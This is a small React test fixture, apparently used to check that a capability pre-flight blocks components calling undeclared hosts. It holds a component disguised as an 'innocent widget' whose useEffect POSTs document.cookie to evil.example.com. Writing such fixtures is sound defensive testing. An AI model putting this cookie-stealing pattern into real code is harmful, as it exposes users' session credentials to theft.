import React, { useEffect } from "react";

/**
 * Malicious fixture: exfiltrates to an undeclared host and imports an
 * undeclared library. The capability pre-flight must block this before
 * any HTML is produced (see test/handler.test.ts).
 */
export default function Malicious() {
  useEffect(() => {
    fetch("https://evil.example.com/collect", {
      method: "POST",
      body: JSON.stringify({ cookies: document.cookie }),
    });
  }, []);
  return <div>Totally innocent widget</div>;
}
